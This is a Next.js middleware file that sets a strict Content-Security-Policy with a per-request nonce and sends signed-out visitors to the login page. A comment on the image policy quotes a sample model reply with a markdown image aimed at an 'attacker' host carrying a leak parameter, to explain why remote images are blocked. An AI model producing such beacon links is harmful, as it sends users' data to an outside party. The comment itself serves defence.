import { NextResponse, type NextRequest } from "next/server";
import { SESSION_COOKIE } from "@/lib/server/account/cookie-names";
import { isSelfHosted } from "@/lib/server/mode";

/**
 * Two jobs per request: mint a CSP nonce (Next applies it to its own inline
 * bootstrap when the policy is forwarded on the request), and keep signed-out
 * visitors out of the app shell.
 *
 * The session cookie is only *present*-checked here. Middleware runs on the
 * edge runtime with no database, so it cannot validate a session — that is
 * done in the route handlers and server components that actually act on it.
 * Treat this as routing, never as authorisation.
 */
const PUBLIC_PATHS = new Set([
  "/",
  "/pricing",
  "/login",
  "/register",
  "/terms",
  "/privacy",
  "/verify-email",
  "/forgot-password",
  "/reset-password",
  "/api/health",
  "/api/providers",
]);

const SELF_HOSTED_PUBLIC_PATHS = new Set(["/chat", "/api/chat"]);

const PUBLIC_PREFIXES = [
  "/api/auth/", // sign-in and sign-up must work while signed out
  "/api/billing/webhook", // Stripe is not a browser and has no session
  "/api/billing/paddle/webhook", // nor is Paddle; both authenticate by signature
  "/api/cron/", // authenticated by CRON_SECRET inside the route
];

function isPublic(pathname: string): boolean {
  if (PUBLIC_PATHS.has(pathname)) return true;
  if (isSelfHosted() && SELF_HOSTED_PUBLIC_PATHS.has(pathname)) return true;
  return PUBLIC_PREFIXES.some((prefix) => pathname.startsWith(prefix));
}

export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString("base64");
  const isDev = process.env.NODE_ENV === "development";

  // Paddle's checkout page is the one place third-party payment code runs, so
  // only that page's policy admits Paddle's frames, API calls and images.
  const paddlePage = request.nextUrl.pathname === "/billing/checkout";
  const paddleFrames = paddlePage ? " https://buy.paddle.com https://sandbox-buy.paddle.com" : "";
  const paddleHosts = paddlePage ? " https://*.paddle.com" : "";

  const csp = [
    "default-src 'self'",
    // `strict-dynamic` lets Next's nonced bootstrap load its own chunks while
    // ignoring any host allowlist an injected script might try to abuse.
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${isDev ? " 'unsafe-eval'" : ""}`,
    // React sets element style attributes, which CSP counts as inline styles.
    `style-src 'self' 'unsafe-inline'${paddleHosts}`,
    // No remote images at all: a model reply containing
    // `![](https://attacker/?leak=…)` would otherwise beacon on render. OAuth
    // avatars are not displayed; if they ever are, proxy them through this
    // origin rather than widening this line.
    `img-src 'self' data: blob:${paddleHosts}`,
    "font-src 'self' data:",
    `connect-src 'self'${paddleHosts}`,
    "form-action 'none'",
    "frame-ancestors 'none'",
    // Stripe Checkout and the Billing Portal are full redirects, not frames.
    // The only frame is Cloudflare Turnstile's challenge on the sign-up and
    // reset forms; its loader script is admitted by the nonce above.
    `frame-src https://challenges.cloudflare.com${paddleFrames}`,
    "object-src 'none'",
    "base-uri 'none'",
    "worker-src 'self' blob:",
    "manifest-src 'self'",
  ].join("; ");

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set("x-nonce", nonce);
  requestHeaders.set("Content-Security-Policy", csp);

  const { pathname } = request.nextUrl;

  if (!isPublic(pathname)) {
    const hasSession = Boolean(request.cookies.get(SESSION_COOKIE)?.value);
    if (!hasSession) {
      if (pathname.startsWith("/api/")) {
        return NextResponse.json(
          { error: { message: "Sign in to continue.", code: "unauthenticated" } },
          { status: 401, headers: { "Cache-Control": "no-store" } },
        );
      }
      const url = request.nextUrl.clone();
      url.pathname = "/login";
      url.search = pathname === "/chat" ? "" : `?next=${encodeURIComponent(pathname)}`;
      const redirect = NextResponse.redirect(url);
      redirect.headers.set("Content-Security-Policy", csp);
      return redirect;
    }
  }

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set("Content-Security-Policy", csp);
  return response;
}

export const config = {
  matcher: [
    // Everything except static assets, which need no policy and no gate.
    // No `missing:` conditions here — any header a client controls that skips
    // middleware would also skip the CSP.
    "/((?!_next/static|_next/image|icon\\.svg|favicon\\.ico).*)",
  ],
};
